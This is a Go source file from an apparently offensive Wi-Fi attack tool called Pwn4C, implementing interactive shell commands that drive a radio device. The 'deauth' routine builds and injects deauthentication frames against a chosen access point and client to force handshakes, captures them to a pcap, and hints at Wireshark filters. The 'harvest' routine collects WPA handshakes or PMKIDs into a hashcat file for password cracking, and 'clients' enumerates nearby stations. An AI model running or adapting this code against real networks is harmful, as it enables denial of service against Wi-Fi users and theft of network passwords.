package console

import (
	"context"
	"fmt"
	"net"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"github.com/3lyly0/Pwn4C/internal/drone"
)

// doListen implements both 'listen' (deauth=false) and 'deauth' (deauth=true).
// The deauth flow injects the burst and keeps the very same session listening
// for the handshake.
func (s *shellState) doListen(deauth bool) {
	channel := 6
	bssid := ""
	label := "the current channel"

	if s.selected != nil {
		channel = s.selected.channel
		bssid = s.selected.bssid
		label = fmt.Sprintf("%s (BSSID %s, ch%d)", s.selected.ssid, s.selected.bssid, s.selected.channel)
	} else {
		fmt.Printf("[*] No network selected — listening on channel %d without a BSSID filter.\n", channel)
		fmt.Print("[*] Channel to listen on (empty = 6): ")
		v, err := s.readLine()
		if err != nil {
			return
		}
		if v = strings.TrimSpace(v); v != "" {
			if ch, err := strconv.Atoi(v); err == nil && ch >= 1 && ch <= 13 {
				channel = ch
			} else {
				fmt.Println("[!] Invalid channel — staying on 6.")
			}
		}
	}

	if deauth && (bssid == "") {
		fmt.Println("[!] Deauth needs a selected network (with a BSSID). Run 'networks' + 'use' first.")
		return
	}

	defName := fmt.Sprintf("capture-%s.pcap", time.Now().Format("20060102-150405"))
	if deauth {
		defName = "handshake.pcap"
	}
	fmt.Printf("[*] Output PCAP (empty = %s): ", defName)
	typed, err := s.readLine()
	if err != nil {
		return
	}
	outPath := strings.TrimSpace(typed)
	if outPath == "" {
		outPath = defName
	}

	if !deauth {
		persist := s.listenPersist
		ttl := 0
		if persist {
			ttl = 3600
		} else if s.profile != nil {
			// A loaded profile supplies the capture defaults; an explicit
			// `listen persist` still wins and keeps its one-hour TTL.
			persist = s.persist
			ttl = s.ttlSec
		}
		s.startMonitor(channel, bssid, outPath, persist, ttl)
		return
	}

	if deauth {
		count := 25
		fmt.Printf("[*] Deauth frame count (empty = %d): ", count)
		v, err := s.readLine()
		if err != nil {
			return
		}
		if v = strings.TrimSpace(v); v != "" {
			if n, err := strconv.Atoi(v); err == nil && n > 0 && n <= 256 {
				count = n
			}
		}

		clientMAC := "ff:ff:ff:ff:ff:ff"
		fmt.Print("[*] Target client MAC (empty = broadcast, usually ignored): ")
		v, err = s.readLine()
		if err != nil {
			return
		}
		if v = strings.TrimSpace(v); v != "" {
			if hw, err := net.ParseMAC(v); err != nil || len(hw) != 6 {
				fmt.Println("[!] Invalid client MAC — aborting.")
				return
			}
			clientMAC = v
		}
		if !s.ops.IsBroadcastMAC(clientMAC) && s.ops.IsGroupMAC(clientMAC) {
			fmt.Println("[!] That is a group/multicast MAC; use a unicast client MAC.")
			return
		}
		if s.ops.IsBroadcastMAC(clientMAC) {
			fmt.Println("[!] Broadcast deauth is ignored by most clients, so the capture")
			fmt.Println("    will probably contain no handshake. Prefer the client MAC.")
			fmt.Print("[*] Continue with broadcast anyway? [y/N]: ")
			v, err = s.readLine()
			if err != nil {
				return
			}
			if !strings.EqualFold(strings.TrimSpace(v), "y") {
				fmt.Println("[-] Cancelled.")
				return
			}
		}

		opts := drone.DefaultFrameOptions()
		opts.Channel = channel
		frameHex, err := drone.BuildManagementFrame(bssid, clientMAC,
			drone.ReasonClass3FromNonAssocSTA, opts)
		if err != nil {
			fmt.Printf("[!] %v\n", err)
			return
		}

		st, err := s.rpc().GetStatus(context.Background())
		if err != nil {
			fmt.Printf("[!] %v\n", err)
			return
		}
		if !st.MonitorActive {
			if err := s.rpc().StartMonitor(context.Background(), channel); err != nil {
				fmt.Printf("[!] Failed to enter monitor mode: %v\n", err)
				return
			}
		} else if st.Channel != channel {
			if err := s.rpc().SetChannel(context.Background(), channel); err != nil {
				fmt.Printf("[!] Failed to switch channel: %v\n", err)
				return
			}
		}

		if err := s.rpc().SetFilter(context.Background(), false, bssid); err != nil {
			fmt.Printf("[!] Warning: BPF filter failed: %v\n", err)
		}

		receiver, frames := s.startReceiver(outPath)
		fmt.Printf("[+] Injecting %d deauth frames against %s...\n", count, bssid)
		txBefore, txBeforeOK := s.ops.ReadInjectFrames(s.rpc())
		res, err := s.rpc().InjectFrame(context.Background(), frameHex, count, 10, 0)
		if err != nil {
			receiver.Close()
			fmt.Printf("[!] Injection failed: %v\n", err)
			return
		}
		fmt.Printf("[+] Injection queued: %d frame(s) (accepted synchronously: %d, dropped: %d, pending: %d)\n",
			res.Queued, res.Sent, res.Failed, res.Pending)
		if res.Failed > 0 {
			fmt.Printf("[!] %d frame(s) were dropped by the drone TX ring (max %d).\n",
				res.Failed, res.QueueMax)
		}
		if res.Pending > 0 {
			if err := s.ops.WaitForTxDrain(s.rpc(), 10*time.Second); err != nil {
				receiver.Close()
				fmt.Printf("[!] Lost contact with the drone during TX: %v\n", err)
				fmt.Println("    It may have reset — run `pwn4c discover` and check its uptime.")
				return
			}
		}
		s.ops.ReportTxDelta(s.rpc(), txBefore, txBeforeOK, res.Sent+res.Pending)
		fmt.Println("[+] Deauth sent — listening for reconnections and handshakes.")
		fmt.Printf("    Capturing %s -> %s\n", label, outPath)
		fmt.Println("    Press Ctrl+C to stop.")

		s.ops.WaitForInterrupt()

		fmt.Println("\n[*] Stopping capture...")
		receiver.Close()
		_ = s.rpc().SetFilter(context.Background(), false, "")
		s.stopMonitorQuietly()
		fmt.Printf("[+] Capture saved: %s\n", outPath)
		reportCapture(frames.Load())
		fmt.Println("    wireshark -r " + outPath + "   (filter: eapol || wlan.fc.type_subtype == 0x0c)")
		return
	}
}

// doHarvest captures a crackable handshake or PMKID and writes a hashcat 22000
// file. It is the in-session twin of `pwn4c harvest`: same daemon table, same
// output, but no reconnect and no exit — the shell keeps the radio as it found
// it.
func (s *shellState) doHarvest() {
	channel := 6
	bssid := ""

	if s.selected != nil {
		channel = s.selected.channel
		bssid = s.selected.bssid
		fmt.Printf("[*] Harvesting %s (BSSID %s, ch%d).\n",
			s.selected.ssid, s.selected.bssid, s.selected.channel)
	} else {
		if s.profile != nil && len(s.channels) > 0 {
			channel = s.channels[0]
		}
		fmt.Printf("[*] No network selected — harvesting on channel %d without a BSSID filter.\n", channel)
		fmt.Print("[*] Channel to harvest on (empty = 6): ")
		v, err := s.readLine()
		if err != nil {
			return
		}
		if v = strings.TrimSpace(v); v != "" {
			if ch, err := strconv.Atoi(v); err == nil && ch >= 1 && ch <= 13 {
				channel = ch
			} else {
				fmt.Println("[!] Invalid channel — staying on 6.")
			}
		}
	}

	timeout := 120
	fmt.Printf("[*] Give up after N seconds (empty = %d): ", timeout)
	v, err := s.readLine()
	if err != nil {
		return
	}
	if v = strings.TrimSpace(v); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 && n <= 3600 {
			timeout = n
		} else {
			fmt.Printf("[!] Invalid timeout — using %ds.\n", timeout)
		}
	}

	kick := false
	if bssid != "" {
		kick = s.askYN("[*] Kick associated clients with a deauth burst first?", false)
	}

	fmt.Print("[*] Output file (empty = hs.hc22000): ")
	v, err = s.readLine()
	if err != nil {
		return
	}
	outPath := strings.TrimSpace(v)
	if outPath == "" {
		outPath = "hs.hc22000"
		if s.outDir != "" {
			outPath = filepath.Join(s.outDir, "hs.hc22000")
		}
	}

	s.startHarvest(channel, bssid, outPath, timeout, kick)
	return
}

// doClients inventories the stations around the selected network (or a channel
// the operator types) and prints them as a table, reusing the CLI's collectors
// so the shell and the standalone command agree.
func (s *shellState) doClients() {
	channel := 6

	if s.selected != nil {
		channel = s.selected.channel
		fmt.Printf("[*] Inventorying stations around %s (BSSID %s, ch%d).\n",
			s.selected.ssid, s.selected.bssid, s.selected.channel)
	} else {
		fmt.Printf("[*] No network selected — listening on channel %d.\n", channel)
		fmt.Print("[*] Channel to listen on (empty = 6): ")
		v, err := s.readLine()
		if err != nil {
			return
		}
		if v = strings.TrimSpace(v); v != "" {
			if ch, err := strconv.Atoi(v); err == nil && ch >= 1 && ch <= 13 {
				channel = ch
			} else {
				fmt.Println("[!] Invalid channel — staying on 6.")
			}
		}
	}

	seconds := 20
	fmt.Printf("[*] Listen for N seconds (empty = %d): ", seconds)
	v, err := s.readLine()
	if err != nil {
		return
	}
	if v = strings.TrimSpace(v); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 && n <= 3600 {
			seconds = n
		} else {
			fmt.Printf("[!] Invalid duration — using %ds.\n", seconds)
		}
	}

	st, err := s.rpc().GetStatus(context.Background())
	if err != nil {
		fmt.Printf("[!] %v\n", err)
		return
	}

	weStarted := false
	if !st.MonitorActive {
		if err := s.rpc().StartMonitor(context.Background(), channel); err != nil {
			fmt.Printf("[!] Failed to enter monitor mode: %v\n", err)
			return
		}
		weStarted = true
	} else if st.Channel != channel {
		if err := s.rpc().SetChannel(context.Background(), channel); err != nil {
			fmt.Printf("[!] Failed to switch channel: %v\n", err)
			return
		}
	}

	// A BSSID filter from an earlier listen session would hide every other
	// station; the inventory wants the whole channel.
	if err := s.rpc().SetFilter(context.Background(), false, ""); err != nil {
		fmt.Printf("[!] Warning: failed to clear the frame filter: %v\n", err)
	}

	// A running session may already hold stations from an earlier run.
	if _, err := s.rpc().GetClients(context.Background(), 0, true); err != nil {
		fmt.Printf("[!] Warning: failed to reset the client table: %v\n", err)
	}

	stations := s.ops.CollectClients(s.rpc(), channel, seconds)

	if weStarted {
		s.stopMonitorQuietly()
	}

	stations = s.ops.FilterClients(stations)
	if len(stations) == 0 {
		fmt.Println("[-] No stations heard.")
		fmt.Println("    Try a longer listen or another channel ('pwn4c networks').")
		return
	}
	s.ops.PrintClientTable(stations, channel)
}
